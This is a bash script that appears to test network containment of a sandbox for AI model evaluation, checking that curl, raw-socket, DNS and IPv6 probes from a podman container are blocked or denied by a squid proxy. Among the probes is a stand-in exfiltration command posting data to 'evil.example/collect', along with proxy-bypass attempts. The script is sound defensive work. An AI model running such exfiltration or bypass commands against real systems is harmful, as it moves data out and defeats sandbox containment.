#!/usr/bin/env bash
# 04: GATE D1/S1 — egress conformance. Every probe must fail (no route) or
# appear DENIED/TUNNEL_DENIED in squid's access.log. One pass = redesign.
set -uo pipefail
R="$HOME/workspace/experiments/minimal-model-evaluation-spike"
OUT="$R/logs/04-probes.txt"; : > "$OUT"
probe() { # desc, command as run inside the cage
  echo "=== $1 ===" >> "$OUT"
  podman run --rm --network cage-net \
    -e HTTP_PROXY=http://squid:3128 -e http_proxy=http://squid:3128 \
    eval-cage timeout 8 bash -c "$2" >> "$OUT" 2>&1
  echo "exit=$?" >> "$OUT"
}
probe "direct external domain (must be unrouted)" "curl -sS -m 6 http://evil.example/x || getent hosts evil.example"
probe "direct external IP (must be unrouted)"     "curl -sS -m 6 http://1.1.1.1/ ; true"
probe "model endpoint without proxy (must be unrouted)" "curl -sS -m 6 http://10.40.0.11:8080/v1/models ; true"
probe "proxy to external domain (must DENY)"      "curl -sS -m 6 http://evil.example/collect -d x=1 ; true"
probe "proxy to wrong port on model host (must DENY)" "curl -sS -m 6 http://10.40.0.11:9/ ; true"
probe "allowed route via proxy (must WORK)"       "curl -sS -m 6 http://10.40.0.11:8080/v1/models"
# true bypass tests: clients that IGNORE the proxy env vars must have no route
probe "noproxy curl to external IP (must be unrouted)" "curl -sS --noproxy '*' -m 5 http://1.1.1.1/ ; true"
probe "noproxy curl to model host (must be unrouted)"  "curl -sS --noproxy '*' -m 5 http://10.40.0.11:8080/v1/models ; true"
probe "raw socket 8.8.8.8:53 (must be unreachable)"    "python3 -c 'import socket; socket.create_connection((\"8.8.8.8\",53),timeout=5)'"
probe "raw socket model host direct (must be unreachable)" "python3 -c 'import socket; socket.create_connection((\"10.40.0.11\",8080),timeout=5)'"
probe "external DNS inside cage (must not resolve)"    "getent hosts evil.example"
probe "IPv6 literal (must be unrouted)"                "curl -sS -m 5 'http://[2606:4700:4700::1111]/' ; true"
echo "=== squid log tail ===" >> "$OUT"
podman exec squid cat /var/log/squid/access.log > "$R/logs/access.log" 2>/dev/null || true
tail -n 30 "$R/logs/access.log" >> "$OUT"
cat "$OUT"
